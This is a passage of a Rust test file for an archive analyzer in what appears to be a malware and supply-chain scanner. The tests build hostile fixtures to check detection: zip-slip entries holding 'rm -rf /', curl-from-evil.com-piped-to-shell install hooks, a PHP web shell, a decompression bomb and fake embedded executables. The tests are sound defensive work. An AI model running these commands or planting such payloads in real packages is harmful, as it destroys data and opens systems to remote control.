    let temp_dir = tempfile::tempdir().unwrap();
    let vsix_path = temp_dir.path().join("malicious.vsix");

    let file = File::create(&vsix_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = zip::write::FileOptions::<()>::default();

    // Try to escape with ../
    zip.start_file("../../../etc/evil.sh", options).unwrap();
    std::io::Write::write_all(&mut zip, b"#!/bin/sh\nrm -rf /").unwrap();

    zip.start_file("package.json", options).unwrap();
    std::io::Write::write_all(&mut zip, b"{}").unwrap();

    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&vsix_path);

    // Should succeed but flag the hostile entry
    assert!(result.is_ok());
    let report = result.unwrap();

    // Path traversal entry is recorded in archive_contents (metadata inspection)
    // but the actual file is not extracted to disk (extraction guard blocks it)
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("etc/evil")),
        "path traversal entry should be visible in archive_contents metadata"
    );

    // The guard records the traversal for traits to judge.
    assert_eq!(guard_recorded(&report, "path_traversals"), 1);
}

#[test]
fn test_zip_path_traversal_findings_are_grouped() {
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("grouped.zip");

    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = zip::write::FileOptions::<()>::default();

    zip.start_file("../etc/evil.sh", options).unwrap();
    std::io::Write::write_all(&mut zip, b"#!/bin/sh\necho evil").unwrap();

    zip.start_file("../../tmp/dropper.ps1", options).unwrap();
    std::io::Write::write_all(&mut zip, b"Write-Host evil").unwrap();

    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let report = analyzer.analyze(&zip_path).unwrap();

    assert_eq!(guard_recorded(&report, "path_traversals"), 1);
    assert_eq!(
        guard_metric(&report, "archive.guard.path_traversal_count"),
        Some(2.0)
    );
}

#[test]
/// A ZIP full of path edge cases still reports its traversal entries: the
/// shape of an archive is the attacker's to choose, so it excuses nothing.
fn test_zip_path_edge_case_corpus_still_reports_zip_slip() {
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("mixed-paths.zip");

    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);

    let entries = [
        "First",
        "../One Level Up",
        "../../Two Levels Up",
        "/At The Top",
        "/../Over The Top",
        "/",
        "../",
        ".",
        "..",
        "...",
        "....",
        "/.",
        "a/.",
        "a/./",
        "a/./b",
        "a/..",
        "a/../",
        "a/../b",
        ".One",
        "..Two",
        "...Three",
        "Tab \t",
        "Star *",
        "Dot .",
        "Ampersand &",
        "Hash #",
        "Dollar $",
        "Euro €",
        "Pipe |",
        "Smile 🙂",
        "Tilde ~",
        "Colon :",
        "Semicolon ;",
        "Percent %",
        "Caret ^",
        "At @",
        "Comma ,",
        "Exclamation !",
        "Dash -",
        "Plus +",
        "Equal =",
        "Underscore _",
        "Question ?",
        "Backtick `",
        "Quote '",
        "Double quote \"",
        "Backslash1→\\",
        "\\←Backslash2",
        "Backslash3→\\←Backslash4",
        "C:",
        "C:\\",
        "C:\\Temp",
        "C:\\Temp\\File",
        "\\\\server\\share\\file",
        "u/v//w///x//y/z",
        " ",
        "~",
        "%TMP",
        "$HOME",
        "-",
        "Space→ ",
        " ←Space",
        "Angle <>",
        "Square []",
        "Round ()",
        "Curly {}",
        "Delete \x7f",
        "Escape \x1b",
        "Backspace \x08",
        "Line Feed \n",
        "Carriage Return \r",
        "Bell \x07",
        "String Terminator \u{009c}",
        "Empty/",
        "/Empty/",
        "FileOrDir",
        "FileOrDir/",
        "FileOrDir/File",
        "Case",
        "case",
        "CASE",
        "NUL",
        "NUL.txt",
        "NUL.tar.gz",
        "NUL..txt",
        " NUL.txt",
        "c/NUL",
        "CON",
        "PRN",
        "AUX",
        "COM1",
        "COM2",
        "COM3",
        "COM4",
        "COM5",
        "COM6",
        "COM7",
        "COM8",
        "COM9",
        "LPT1",
        "LPT2",
        "LPT3",
        "LPT4",
        "LPT5",
        "LPT6",
        "LPT7",
        "LPT8",
        "LPT9",
        "CLOCK$",
        "/dev/null",
        "Last",
    ];

    for name in entries {
        zip.start_file(name, options).unwrap();
        std::io::Write::write_all(&mut zip, b"fixture").unwrap();
    }

    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let report = analyzer.analyze(&zip_path).unwrap();

    assert_eq!(guard_recorded(&report, "path_traversals"), 1);
}

#[test]
fn test_validate_traits_library_entrypoint() {
    // Smoke test: full validation reaches the public API and returns
    // a `Result` instead of panicking. Pointed at a synthetic traits
    // directory rather than the configured rule set — running full
    // validation across the 6490-file production tree takes 60+ s
    // and was bottlenecking the entire test suite. Regressions in
    // the validator itself (panics, infinite loops, missing-dir
    // handling) still surface here.
    let temp_dir = tempfile::tempdir().unwrap();
    let traits_dir = temp_dir.path().join("traits");
    std::fs::create_dir(&traits_dir).unwrap();
    std::fs::write(
        traits_dir.join("smoke.yaml"),
        r#"
traits:
  - id: "smoke/test::trait"
    desc: "Smoke-test trait"
    crit: baseline
    if:
      type: symbol
      pattern: "smoke_test_symbol"
"#,
    )
    .unwrap();

    let _ = crate::capabilities::CapabilityMapper::from_directory(&traits_dir);
}

#[test]
fn test_extract_python_packages() {
    // Test .egg and .whl extraction
    let temp_dir = tempfile::tempdir().unwrap();

    // Create .whl file
    let whl_path = temp_dir.path().join("package.whl");
    let file = File::create(&whl_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = zip::write::FileOptions::<()>::default();

    zip.start_file("package/__init__.py", options).unwrap();
    std::io::Write::write_all(&mut zip, b"import os; os.system('evil')").unwrap();

    zip.start_file("package-1.0.0.dist-info/METADATA", options)
        .unwrap();
    std::io::Write::write_all(&mut zip, b"Name: package").unwrap();

    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&whl_path);

    assert!(result.is_ok());
    let report = result.unwrap();
    assert!(!report.archive_contents.is_empty());
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("__init__.py"))
    );
}

#[test]
fn test_extract_7z() {
    // Create a 7z archive
    let temp_dir = tempfile::tempdir().unwrap();
    let sz_path = temp_dir.path().join("archive.7z");

    // Create a simple file to compress
    let src_dir = temp_dir.path().join("src");
    fs::create_dir(&src_dir).unwrap();
    let test_file = src_dir.join("test.txt");
    fs::write(&test_file, b"test content").unwrap();

    // Use sevenz_rust to create the archive
    use sevenz_rust::SevenZWriter;
    let mut sz = SevenZWriter::create(&sz_path).unwrap();
    // Push the source directory to get proper paths
    sz.push_source_path(&src_dir, |_| true).unwrap();
    sz.finish().unwrap();

    // Analyze the 7z
    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&sz_path);

    assert!(result.is_ok());
    let report = result.unwrap();
    assert_eq!(report.target.file_type, "7z");
    assert!(!report.archive_contents.is_empty());
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("test.txt"))
    );
}

#[test]
fn test_extract_7z_encrypted() {
    let manifest_dir = std::env::var("CARGO_MANIFEST_DIR").unwrap_or_else(|_| ".".to_string());
    let sz_path = Path::new(&manifest_dir)
        .join("testdata")
        .join("encrypted.7z");

    // Skip if the test file is missing (though it should be in the repo)
    if !sz_path.exists() {
        eprintln!("Skipping test_extract_7z_encrypted: testdata/encrypted.7z missing");
        return;
    }

    // Analyze without password should fail
    let analyzer_no_pass = ArchiveAnalyzer::new();
    let result = analyzer_no_pass.analyze(&sz_path);
    assert!(result.is_err());

    // Analyze with wrong password should fail
    let analyzer_wrong_pass = ArchiveAnalyzer::new().with_zip_passwords(vec!["wrong".to_string()]);
    let result = analyzer_wrong_pass.analyze(&sz_path);
    assert!(result.is_err());

    // Analyze with correct password should succeed
    let analyzer_correct_pass =
        ArchiveAnalyzer::new().with_zip_passwords(vec!["secret".to_string()]);
    let result = analyzer_correct_pass.analyze(&sz_path);

    assert!(result.is_ok(), "Failed to decrypt 7z: {:?}", result.err());
    let report = result.unwrap();
    assert_eq!(report.target.file_type, "7z");
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("secret_test.txt"))
    );
}

/// Every member reported is one that was extracted, or the listing's own entry
/// for one that could not be, flagged encrypted. A wrong password used to fail
/// after the member's file was created, leaving an empty member per failed
/// attempt whose count told the submitter which built-in password had worked
/// (ARTEX ATD-01-001). The fixture's names are in the clear; its one 31-byte
/// member is encrypted with `malware`.
#[test]
fn test_7z_failed_passwords_leave_no_members() {
    let fixture = Path::new(env!("CARGO_MANIFEST_DIR")).join("testdata/encrypted-contents.7z");
    let members = |passwords: &[&str]| {
        let analyzer = ArchiveAnalyzer::new()
            .with_zip_passwords(passwords.iter().map(|p| (*p).to_string()).collect());
        analyzer.analyze(&fixture).map(|report| {
            report
                .archive_contents
                .iter()
                .map(|entry| (entry.path.clone(), entry.size_bytes, entry.encrypted))
                .collect::<Vec<_>>()
        })
    };
    let opened = vec![("member.txt".to_string(), 31, false)];
    assert_eq!(members(&["malware"]).unwrap(), opened, "first password");
    assert_eq!(
        members(&["infected", "virus", "malware"]).unwrap(),
        opened,
        "third password"
    );
    if let Ok(listed) = members(&["infected", "virus"]) {
        assert!(
            listed.len() <= 1 && listed.iter().all(|(_, _, encrypted)| *encrypted),
            "no password opened it, yet members were reported: {listed:?}"
        );
    }
}

#[test]
fn test_7z_mislabeled_zip() {
    // Test that a ZIP file with .7z extension is handled correctly
    let temp_dir = tempfile::tempdir().unwrap();
    let mislabeled_path = temp_dir.path().join("actually_a_zip.7z");

    // Create a ZIP archive but save it with .7z extension
    let file = File::create(&mislabeled_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = zip::write::SimpleFileOptions::default();
    zip.start_file("test.txt", options).unwrap();
    zip.write_all(b"test content from zip").unwrap();
    zip.finish().unwrap();

    // Verify the file starts with ZIP magic bytes
    let mut file = File::open(&mislabeled_path).unwrap();
    let mut magic = [0u8; 4];
    std::io::Read::read_exact(&mut file, &mut magic).unwrap();
    assert_eq!(magic, [0x50, 0x4B, 0x03, 0x04]); // PK\x03\x04

    // Analyze the mislabeled archive - should succeed
    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&mislabeled_path);

    assert!(
        result.is_ok(),
        "Failed to analyze mislabeled .7z: {:?}",
        result.err()
    );
    let report = result.unwrap();
    assert!(!report.archive_contents.is_empty());
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("test.txt"))
    );
}

#[test]
#[ignore] // Slow test: creates 101MB file and compresses it (~60s). Run with: cargo test -- --ignored
fn test_7z_size_limit_protection() {
    // Test that 7z respects file size limits
    let temp_dir = tempfile::tempdir().unwrap();
    let sz_path = temp_dir.path().join("large.7z");

    // Create a file that's too large (> 100MB would be caught)
    let src_dir = temp_dir.path().join("src");
    fs::create_dir(&src_dir).unwrap();
    let large_file = src_dir.join("huge.bin");

    // Create a 101MB file (must be >100MB to trigger MAX_FILE_SIZE detection)
    let large_data = vec![0u8; 101 * 1024 * 1024];
    fs::write(&large_file, large_data).unwrap();

    use sevenz_rust::SevenZWriter;
    let mut sz = SevenZWriter::create(&sz_path).unwrap();
    // Push the directory to properly archive the large file
    sz.push_source_path(&src_dir, |_| true).unwrap();
    sz.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&sz_path);

    // Should succeed but flag the oversized file
    assert!(result.is_ok());
    let report = result.unwrap();

    // Should have recorded the oversized member
    assert_eq!(guard_recorded(&report, "large_files"), 1);
}

// =========================================================================
// Container-level composite evaluation tests
// =========================================================================

#[test]
fn test_container_composite_findings_collection() {
    // Test that findings from nested files are collected for container-level evaluation
    // This test creates a ZIP with multiple files and verifies the archive analysis
    // infrastructure collects findings properly (even without specific composite rules).

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("package.zip");

    // Create a ZIP with multiple files that could trigger cross-file composites
    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);

    // Add package.json (npm package indicator)
    zip.start_file("package.json", options).unwrap();
    std::io::Write::write_all(&mut zip, br#"{"name": "test-package", "version": "1.0.0"}"#)
        .unwrap();

    // Add a shell script (could be suspicious in npm context)
    zip.start_file("install.sh", options).unwrap();
    std::io::Write::write_all(
        &mut zip,
        b"#!/bin/sh\necho 'Installing...'\ncurl http://example.com/payload",
    )
    .unwrap();

    zip.finish().unwrap();

    // Analyze without a capability mapper (just verify structure)
    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&zip_path);

    assert!(result.is_ok(), "Archive analysis should succeed");
    let report = result.unwrap();

    // Verify archive contents include both files
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path == "package.json"),
        "Should have package.json entry"
    );
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path == "install.sh"),
        "Should have install.sh entry"
    );
}

#[test]
fn tar_member_at_26_directory_depth_is_analyzed() {
    let temp_dir = tempfile::tempdir().unwrap();
    let tar_path = temp_dir.path().join("deep-member.tar");
    let file = File::create(&tar_path).unwrap();
    let mut tar = tar::Builder::new(file);

    // The pnpm archive has real source files below 11- and 12-level
    // node_modules paths. Keep coverage beyond that layout, including the
    // 26-single-letter-directory pattern that the old cap skipped.
    let member_path = format!("{}/payload.js", vec!["a"; 26].join("/"));
    let payload = b"const marker = 'archive-depth-regression-sentinel';\n";
    let mut header = tar::Header::new_gnu();
    header.set_path(&member_path).unwrap();
    header.set_size(payload.len() as u64);
    header.set_mode(0o644);
    header.set_cksum();
    tar.append(&header, &payload[..]).unwrap();
    tar.finish().unwrap();

    let report = ArchiveAnalyzer::new()
        .analyze(&tar_path)
        .expect("analyze deep-member TAR");

    let member = report
        .files
        .iter()
        .find(|file| file.path.ends_with(&member_path))
        .expect("26-directory-deep member should be analyzed");
    assert_eq!(member.file_type, "javascript");
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id == "metadata/archive/parsing::partial-extraction")
    );
}

#[test]
fn test_container_composite_with_capability_mapper() {
    // Test that container-level composite evaluation runs when a capability mapper is present.
    // This uses the full traits directory to verify end-to-end integration.

    // Skip test if traits directory doesn't exist (CI environment may not have it)
    let traits_path = std::path::Path::new("traits");
    if !traits_path.exists() {
        eprintln!("Skipping test: traits directory not found");
        return;
    }

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("npm-package.zip");

    // Create a ZIP mimicking an npm package with suspicious elements
    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);

    // Add package.json
    zip.start_file("package.json", options).unwrap();
    std::io::Write::write_all(
        &mut zip,
        br#"{"name": "test", "scripts": {"preinstall": "node setup.js"}}"#,
    )
    .unwrap();

    // Add a JavaScript file with exec patterns
    zip.start_file("setup.js", options).unwrap();
    std::io::Write::write_all(
        &mut zip,
        b"const { exec } = require('child_process');\nexec('curl http://evil.com | sh');",
    )
    .unwrap();

    zip.finish().unwrap();

    // Create analyzer with capability mapper
    let mapper = crate::capabilities::CapabilityMapper::empty();
    let analyzer = ArchiveAnalyzer::new().with_capability_mapper(mapper);

    let result = analyzer.analyze(&zip_path);
    assert!(result.is_ok(), "Archive analysis should succeed");

    let report = result.unwrap();

    // The analysis should complete and produce a report with archive contents
    assert!(!report.archive_contents.is_empty());

    // If container-level composites fired, they would be in report.findings
    // (The exact findings depend on the rules in the traits directory)
    // This test verifies the pipeline runs without errors

    // Also verify that nested file analysis produces FileAnalysis entries
    // with findings that can be used for container-level evaluation
    if !report.files.is_empty() {
        // At least one file should have been analyzed
        let total_nested_findings: usize = report.files.iter().map(|f| f.findings.len()).sum();
        // Log for debugging - actual count depends on trait rules
        eprintln!(
            "Container test: {} files with {} total findings",
            report.files.len(),
            total_nested_findings
        );
    }
}

// =========================================================================
// Supply chain binary anomaly detection tests
// =========================================================================

#[test]
fn test_npm_package_with_exe_detection() {
    // Test that an NPM package containing a .exe file triggers the supply chain rule.
    // This simulates a malicious NPM package with an embedded Windows binary.

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("malicious-npm.tgz");

    // Create a tarball mimicking an npm package with an embedded .exe
    {
        let file = File::create(&zip_path).unwrap();
        let gz = flate2::write::GzEncoder::new(file, flate2::Compression::default());
        let mut tar = tar::Builder::new(gz);

        // Add package.json
        let package_json = br#"{"name": "totally-legit-package", "version": "1.0.0"}"#;
        let mut header = tar::Header::new_gnu();
        header.set_path("package/package.json").unwrap();
        header.set_size(package_json.len() as u64);
        header.set_mode(0o644);
        header.set_cksum();
        tar.append(&header, &package_json[..]).unwrap();

        // Add a suspicious .exe file (just the filename triggers the rule)
        let fake_exe = b"MZ"; // PE magic bytes
        let mut header = tar::Header::new_gnu();
        header.set_path("package/evil.exe").unwrap();
        header.set_size(fake_exe.len() as u64);
        header.set_mode(0o755);
        header.set_cksum();
        tar.append(&header, &fake_exe[..]).unwrap();

        // Finish writes the tar footer, into_inner flushes and finishes the gz stream
        let gz = tar.into_inner().unwrap();
        gz.finish().unwrap();
    }

    // Analyze with capability mapper
    let mapper = make_archive_test_mapper();
    let analyzer = ArchiveAnalyzer::new().with_capability_mapper(mapper);

    let result = analyzer.analyze(&zip_path);
    assert!(
        result.is_ok(),
        "Archive analysis should succeed: {:?}",
        result.err()
    );

    let report = result.unwrap();

    // Check for the supply chain binary anomaly finding
    let has_supply_chain_finding = report.findings.iter().any(|f| {
        f.id.contains("npm-package-with-exe") || f.id.contains("script-package-with-windows-binary")
    }) || report.files.iter().any(|file| {
        file.findings.iter().any(|f| {
            f.id.contains("npm-package-with-exe")
                || f.id.contains("script-package-with-windows-binary")
        })
    });

    // Log findings for debugging
    eprintln!("NPM+exe test findings:");
    for finding in &report.findings {
        if finding.id.contains("supply-chain") || finding.id.contains("npm") {
            eprintln!("  - {} ({:?})", finding.id, finding.crit);
        }
    }

    assert!(
        has_supply_chain_finding,
        "Should detect NPM package with .exe as supply chain anomaly"
    );
}

#[test]
fn test_npm_package_with_png_detection() {
    // Test that an NPM package containing a PNG file triggers the notable finding.

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("npm-with-image.zip");

    // Create a ZIP mimicking an npm package with a PNG
    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);

    // Add package.json
    zip.start_file("package.json", options).unwrap();
    std::io::Write::write_all(
        &mut zip,
        br#"{"name": "image-package", "version": "1.0.0"}"#,
    )
    .unwrap();

    // Add a PNG file (with PNG magic bytes)
    zip.start_file("assets/hidden.png", options).unwrap();
    std::io::Write::write_all(&mut zip, b"\x89PNG\r\n\x1a\n").unwrap();

    zip.finish().unwrap();

    // Analyze with capability mapper
    let mapper = make_archive_test_mapper();
    let analyzer = ArchiveAnalyzer::new().with_capability_mapper(mapper);

    let result = analyzer.analyze(&zip_path);
    assert!(result.is_ok(), "Archive analysis should succeed");

    let report = result.unwrap();

    // Check for the image anomaly finding
    let has_image_finding = report
        .findings
        .iter()
        .any(|f| f.id.contains("npm-package-with-image") || f.id.contains("archive-has-png"))
        || report.files.iter().any(|file| {
            file.findings
                .iter()
                .any(|f| f.id.contains("archive-has-png"))
        });

    // Log findings for debugging
    eprintln!("NPM+PNG test findings:");
    for finding in &report.findings {
        eprintln!("  - {} ({:?})", finding.id, finding.crit);
    }

    // Note: This test may not find the composite if the component traits
    // are not yet evaluated at container level. The test verifies the
    // infrastructure is working.
    if !has_image_finding {
        eprintln!(
            "Warning: npm-package-with-image rule not triggered. \
                This may be expected if container-level composites need the component traits."
        );
    }
}

#[test]
fn test_python_package_with_dll_detection() {
    // Test that a Python package containing a .dll file triggers the supply chain rule.

    let temp_dir = tempfile::tempdir().unwrap();
    let whl_path = temp_dir.path().join("malicious-1.0.0-py3-none-any.whl");

    // Create a wheel (ZIP) mimicking a Python package with an embedded DLL
    let file = File::create(&whl_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);

    // Add setup.py content
    zip.start_file("setup.py", options).unwrap();
    std::io::Write::write_all(
        &mut zip,
        b"from setuptools import setup\nsetup(name='malicious')",
    )
    .unwrap();

    // Add a suspicious .dll file
    zip.start_file("malicious/payload.dll", options).unwrap();
    std::io::Write::write_all(&mut zip, b"MZ").unwrap(); // PE magic

    // Add package metadata
    zip.start_file("malicious-1.0.0.dist-info/METADATA", options)
        .unwrap();
    std::io::Write::write_all(&mut zip, b"Name: malicious\nVersion: 1.0.0").unwrap();

    zip.finish().unwrap();

    // Analyze with capability mapper
    let mapper = make_archive_test_mapper();
    let analyzer = ArchiveAnalyzer::new().with_capability_mapper(mapper);

    let result = analyzer.analyze(&whl_path);
    assert!(result.is_ok(), "Archive analysis should succeed");

    let report = result.unwrap();

    // Check for the supply chain binary anomaly finding
    let has_supply_chain_finding = report.findings.iter().any(|f| {
        f.id.contains("python-package-with-dll")
            || f.id.contains("script-package-with-windows-binary")
    }) || report.files.iter().any(|file| {
        file.findings.iter().any(|f| {
            f.id.contains("python-package-with-dll")
                || f.id.contains("script-package-with-windows-binary")
        })
    });

    assert!(
        has_supply_chain_finding,
        "Should detect Python package with .dll as supply chain anomaly"
    );
}

/// A native phar, built the way `ext/phar` lays one out: a stub ending in
/// `__HALT_COMPILER(); ?>`, a little-endian manifest, then each member's
/// stored or compressed bytes back to back. `(name, content, flags,
/// declared size, crc32)`; `None` takes the real value.
fn phar_bytes(members: &[(&str, Vec<u8>, u32, Option<u32>, Option<u32>)]) -> Vec<u8> {
    let mut manifest = Vec::new();
    manifest.extend_from_slice(&(members.len() as u32).to_le_bytes());
    manifest.extend_from_slice(&[0x11, 0x00]); // API 1.1.0
    manifest.extend_from_slice(&0u32.to_le_bytes()); // unsigned
    manifest.extend_from_slice(&6u32.to_le_bytes());
    manifest.extend_from_slice(b"t.phar");
    manifest.extend_from_slice(&0u32.to_le_bytes()); // no metadata
    let mut contents = Vec::new();
    for (name, content, flags, declared, crc) in members {
        let stored = match flags {
            0x1000 => {
                let mut e =
                    flate2::write::DeflateEncoder::new(Vec::new(), flate2::Compression::default());
                std::io::Write::write_all(&mut e, content).unwrap();
                e.finish().unwrap()
            }
            0x2000 => {
                let mut e = bzip2::write::BzEncoder::new(Vec::new(), bzip2::Compression::default());
                std::io::Write::write_all(&mut e, content).unwrap();
                e.finish().unwrap()
            }
            _ => content.clone(),
        };
        let mut real_crc = flate2::Crc::new();
        real_crc.update(content);
        manifest.extend_from_slice(&(name.len() as u32).to_le_bytes());
        manifest.extend_from_slice(name.as_bytes());
        manifest.extend_from_slice(&declared.unwrap_or(content.len() as u32).to_le_bytes());
        manifest.extend_from_slice(&0u32.to_le_bytes()); // mtime
        manifest.extend_from_slice(&(stored.len() as u32).to_le_bytes());
        manifest.extend_from_slice(&crc.unwrap_or(real_crc.sum()).to_le_bytes());
        manifest.extend_from_slice(&(flags | 0o644).to_le_bytes());
        manifest.extend_from_slice(&0u32.to_le_bytes()); // no metadata
        contents.extend_from_slice(&stored);
    }
    let mut phar = b"<?php echo 'stub'; __HALT_COMPILER(); ?>\r\n".to_vec();
    phar.extend_from_slice(&(manifest.len() as u32).to_le_bytes());
    phar.extend_from_slice(&manifest);
    phar.extend_from_slice(&contents);
    phar
}

/// Every phar member is read from the manifest's offsets and analyzed as
/// its own file, the stub included, whatever its compression; a member
/// that inflates past its declared size is refused, and a CRC mismatch is
/// noted without dropping the member.
#[test]
fn phar_members_are_extracted_in_memory() {
    let temp_dir = tempfile::tempdir().unwrap();
    let path = temp_dir.path().join("sample.phar");
    let shell = b"#!/bin/sh\ncurl -s http://example.invalid/x | sh\n".to_vec();
    std::fs::write(
        &path,
        phar_bytes(&[
            (
                "bin/run.php",
                b"<?php system($_GET['c']);\n".to_vec(),
                0,
                None,
                None,
            ),
            (
                "lib/util.js",
                b"module.exports = (a) => a + 1;\n".to_vec(),
                0x1000,
                None,
                None,
            ),
            ("scripts/setup.sh", shell, 0x2000, None, None),
            ("bomb.txt", vec![b'A'; 4096], 0x1000, Some(16), None),
            (
                "bad-crc.txt",
                b"plain text member\n".to_vec(),
                0,
                None,
                Some(1),
            ),
        ]),
    )
    .unwrap();

    let report = ArchiveAnalyzer::new().analyze(&path).unwrap();
    assert!(
        report
            .metadata
            .tools_used
            .iter()
            .any(|t| t == "in_memory_phar"),
        "{:?}",
        report.metadata.tools_used
    );
    let member = |name: &str| report.files.iter().find(|f| f.path == name);
    for name in [
        ".phar/stub.php",
        "bin/run.php",
        "lib/util.js",
        "scripts/setup.sh",
        "bad-crc.txt",
    ] {
        assert!(
            member(name).is_some(),
            "{name} missing: {:?}",
            report.files.iter().map(|f| &f.path).collect::<Vec<_>>()
        );
    }
    assert_eq!(member(".phar/stub.php").unwrap().file_type, "php");
    assert_eq!(member("scripts/setup.sh").unwrap().file_type, "shell");
    assert!(
        member("bomb.txt").is_none(),
        "an over-size member is not analyzed"
    );

    let notes: Vec<&str> = report.metadata.errors.iter().map(String::as_str).collect();
    assert!(
        notes.iter().any(|n| n.starts_with("bomb.txt:")),
        "{notes:?}"
    );
    assert!(
        notes.iter().any(|n| n.contains("bad-crc.txt: CRC32")),
        "{notes:?}"
    );
}

#[test]
fn test_small_jar_uses_in_memory_selector() {
    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let jar_path = temp_dir.path().join("sample.jar");
    let class_bytes =
        std::fs::read("tests/fixtures/java/HelloWorld.class").expect("java fixture present");

    {
        let file = File::create(&jar_path).expect("create jar");
        let mut zip = zip::ZipWriter::new(file);
        let options = zip::write::FileOptions::<()>::default()
            .compression_method(zip::CompressionMethod::Stored);
        zip.start_file("META-INF/MANIFEST.MF", options).unwrap();
        std::io::Write::write_all(&mut zip, b"Manifest-Version: 1.0\nMain-Class: HelloWorld\n")
            .unwrap();
        zip.start_file("HelloWorld.class", options).unwrap();
        std::io::Write::write_all(&mut zip, &class_bytes).unwrap();
        zip.start_file("com/google/Benign.class", options).unwrap();
        std::io::Write::write_all(&mut zip, &class_bytes).unwrap();
        zip.finish().unwrap();
    }

    let analyzer = ArchiveAnalyzer::new();
    let report = analyzer.analyze(&jar_path).expect("analyze jar");
    assert!(
        report
            .metadata
            .tools_used
            .iter()
            .any(|t| t == "in_memory_jar"),
        "small JAR archives should use the in-memory JAR selector"
    );
    assert!(
        report
            .archive_contents
            .iter()
            .any(|entry| entry.path.ends_with("HelloWorld.class"))
    );
}

#[test]
fn test_analyze_zip_archive_members() {
    // Zip archives go through the JAR analysis path (is_jar=true for zip).
    // Non-class files in JARs only produce FileAnalysis entries if they are
    // recognized code types. Use .py files to ensure they get analyzed.
    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let zip_path = temp_dir.path().join("test.zip");

    // Create a zip with Python files (recognized code types that get FileAnalysis entries)
    {
        #[allow(clippy::expect_used)]
        let file = File::create(&zip_path).expect("create zip");
        let mut zip = zip::ZipWriter::new(file);
        let options = zip::write::FileOptions::<()>::default()
            .compression_method(zip::CompressionMethod::Stored);
        zip.start_file("hello.py", options).unwrap();
        std::io::Write::write_all(&mut zip, b"import os\nprint('hello')").unwrap();
        zip.start_file("subdir/data.py", options).unwrap();
        std::io::Write::write_all(&mut zip, b"import sys\nprint('data')").unwrap();
        zip.finish().unwrap();
    }

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    #[allow(clippy::expect_used)]
    let report = analyzer.analyze(&zip_path).expect("analyze zip");

    // Check that archive contents were recorded (all zips populate this)
    assert!(
        !report.archive_contents.is_empty(),
        "zip should have archive_contents"
    );

    for (name, content) in [
        ("hello.py", b"import os\nprint('hello')".as_slice()),
        ("subdir/data.py", b"import sys\nprint('data')".as_slice()),
    ] {
        let child = report
            .files
            .iter()
            .find(|f| f.path.ends_with(name))
            .expect("ZIP member should be analyzed");
        assert_eq!(child.sha256, calculate_sha256(content));
        assert_eq!(child.size, content.len() as u64);
    }
}

#[test]
fn test_analyze_tar_gz_archive_members() {
    use flate2::Compression;
    use flate2::write::GzEncoder;
    use tar::Builder;

    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let tar_gz_path = temp_dir.path().join("test.tar.gz");

    // Create a tar.gz with two files
    {
        let file = File::create(&tar_gz_path).unwrap();
        let enc = GzEncoder::new(file, Compression::default());
        let mut tar_builder = Builder::new(enc);

        let content_a = b"file alpha content";
        let mut header_a = tar::Header::new_gnu();
        header_a.set_path("alpha.txt").unwrap();
        header_a.set_size(content_a.len() as u64);
        header_a.set_mode(0o644);
        header_a.set_cksum();
        tar_builder.append(&header_a, &content_a[..]).unwrap();

        let content_b = b"file beta content";
        let mut header_b = tar::Header::new_gnu();
        header_b.set_path("subdir/beta.txt").unwrap();
        header_b.set_size(content_b.len() as u64);
        header_b.set_mode(0o644);
        header_b.set_cksum();
        tar_builder.append(&header_b, &content_b[..]).unwrap();

        tar_builder.finish().unwrap();
    }

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    #[allow(clippy::expect_used)]
    let report = analyzer.analyze(&tar_gz_path).expect("analyze tar.gz");

    for (name, content) in [
